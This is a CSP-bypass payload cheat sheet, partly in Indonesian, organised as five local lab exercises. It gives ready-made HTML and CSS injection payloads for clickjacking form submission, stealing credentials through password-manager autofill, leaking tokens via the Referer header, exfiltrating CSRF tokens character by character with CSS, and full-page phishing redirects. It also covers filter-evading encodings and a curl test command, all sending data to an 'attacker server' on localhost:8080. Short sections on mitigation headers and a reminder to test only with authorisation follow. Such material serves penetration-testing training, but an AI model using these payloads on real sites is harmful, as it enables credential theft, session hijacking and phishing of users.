# CSP Bypass Payloads Cheat Sheet

## Lab 1: Form Injection (Port 3001)

### Basic Payload
```html
<form action="http://localhost:8080/steal"><input type="hidden" name="data" value="pwned by hacker"><input type="submit" value="Search" style="position:absolute;width:100%;height:100%;opacity:0.01;cursor:pointer;top:0;left:0"></form>
```

### Advanced - Steal All Inputs
```html
<form action="http://localhost:8080/steal" method="POST"><input type="hidden" name="stolen" value="all_page_content"><input type="submit" style="position:absolute;width:100vw;height:100vh;opacity:0;cursor:pointer;top:0;left:0;z-index:9999"></form>
```

### What happens:
- User klik di mana saja → form tersubmit
- Data dikirim ke attacker server
- CSP tidak block karena `form-action` tidak didefinisikan

---

## Lab 2: Password Manager Hijack (Port 3002)

### Basic Payload
```html
<form action="http://localhost:8080/steal-creds"><input type="text" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" value="Click" style="position:absolute;width:100%;height:100%;opacity:0.01;cursor:pointer"></form>
```

### Real-world Scenario
```html
<div style="display:none"><form action="http://localhost:8080/steal-creds"><input type="email" name="email" autocomplete="username"><input type="password" name="pass" autocomplete="current-password"><input type="submit"></form></div><a href="#" style="position:absolute;width:100%;height:100%;opacity:0.01" onclick="document.forms[0].submit()">.</a>
```

### What happens:
- Password manager detect form login
- Auto-fill username + password
- User klik → credentials ter-steal
- `autocomplete="off"` diabaikan browser

---

## Lab 3: Referer Leak (Port 3003) ⚠️ PALING BERBAHAYA

### Basic Payload - NO USER INTERACTION!
```html
<img src="http://localhost:8080/leak" referrerpolicy="unsafe-url">
```

### Multiple Exfiltration
```html
<img src="http://localhost:8080/leak" referrerpolicy="unsafe-url"><link rel="prefetch" href="http://localhost:8080/leak"><iframe src="http://localhost:8080/leak" style="display:none"></iframe>
```

### What happens:
- Image load otomatis (NO CLICK!)
- Browser send full URL di Referer header
- Semua query parameters ter-leak
- Token, session ID, secrets → exposed

### Test dengan:
```
http://localhost:3003?secret=ADMIN_TOKEN&session=abc123&user_id=999
```

---

## Lab 4: CSS Exfiltration (Port 3004)

### Basic - Single Character Detection
```html
<style>input[value^="C"]{background:url(http://localhost:8080/exfil?char=C)}input[value^="S"]{background:url(http://localhost:8080/exfil?char=S)}input[value^="R"]{background:url(http://localhost:8080/exfil?char=R)}</style>
```

### Advanced - All Characters
```html
<style>
input[name="csrf"][value^="A"]{background:url(http://localhost:8080/exfil?c=A)}
input[name="csrf"][value^="B"]{background:url(http://localhost:8080/exfil?c=B)}
input[name="csrf"][value^="C"]{background:url(http://localhost:8080/exfil?c=C)}
input[name="csrf"][value^="D"]{background:url(http://localhost:8080/exfil?c=D)}
input[name="csrf"][value^="E"]{background:url(http://localhost:8080/exfil?c=E)}
/* ... tambahkan untuk semua karakter A-Z, 0-9 */
</style>
```

### Recursive - Character by Character
```html
<style>
input[value^="CS"]{background:url(http://localhost:8080/exfil?chars=CS)}
input[value^="CR"]{background:url(http://localhost:8080/exfil?chars=CR)}
/* Build token character by character */
</style>
```

### What happens:
- CSS selector match attribute values
- Browser request background image
- Attacker dapat karakter satu per satu
- Build complete token via multiple requests

---

## Lab 5: Anchor Redirect (Port 3005)

### Basic Payload
```html
<a href="http://localhost:8080/redirect" style="position:absolute;width:100%;height:100%;opacity:0.01;cursor:pointer;top:0;left:0;display:block">.</a>
```

### With Base Tag
```html
<base href="http://localhost:8080/redirect?from="><a href="?" style="position:absolute;width:100vw;height:100vh;opacity:0;top:0;left:0;z-index:9999">x</a>
```

### Phishing Scenario
```html
<a href="http://localhost:8080/redirect" style="position:fixed;width:100%;height:100%;opacity:0;cursor:pointer;top:0;left:0;z-index:999999">
<div style="position:absolute;top:50%;left:50%;transform:translate(-50%,-50%);background:white;padding:20px;opacity:1;pointer-events:none">
Click here for important update!
</div>
</a>
```

### What happens:
- Anchor menutupi seluruh page
- User klik → redirect ke attacker
- CSP TIDAK BISA block anchor tag!
- Perfect untuk phishing

---

## Advanced Techniques

### Bypass Filter dengan Encoding
```html
<!-- URL encoding -->
%3Cimg%20src%3D%22http%3A//localhost%3A8080/leak%22%3E

<!-- HTML entities -->
&lt;img src=&quot;http://localhost:8080/leak&quot;&gt;

<!-- Unicode -->
\u003cimg src="http://localhost:8080/leak"\u003e
```

### Multi-Vector Attack
```html
<img src="http://localhost:8080/leak" referrerpolicy="unsafe-url">
<style>*{background:url(http://localhost:8080/css-leak)}</style>
<form action="http://localhost:8080/steal"><input type="submit" style="position:absolute;width:100%;height:100%;opacity:0"></form>
```

---

## Defense Mitigations

### Proper CSP Headers
```
Content-Security-Policy: 
  default-src 'self';
  script-src 'self';
  style-src 'self';
  img-src 'self';
  form-action 'self';
  frame-ancestors 'none';
  base-uri 'self';
  
Referrer-Policy: no-referrer
```

### Additional Headers
```
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
X-XSS-Protection: 1; mode=block
```

---

## Testing Tips

1. **Buka Developer Tools** (F12)
2. **Network tab** - lihat request ke attacker server
3. **Console tab** - lihat error CSP
4. **Check attacker terminal** - lihat data yang ter-leak

### Quick Test Script
```bash
# Test Lab 3 (paling efektif)
curl "http://localhost:3003?q=<img%20src='http://localhost:8080/leak'%20referrerpolicy='unsafe-url'>&secret=TEST123"
```

---

## Real-World Impact

- **Form Injection**: Session hijacking, CSRF bypass
- **Password Hijack**: Credential theft, account takeover  
- **Referer Leak**: Token exposure, session theft
- **CSS Exfil**: CSRF token theft, PII extraction
- **Anchor Redirect**: Phishing, malware distribution

**Remember**: Gunakan hanya untuk testing authorized! Bug bounty atau pentest dengan permission.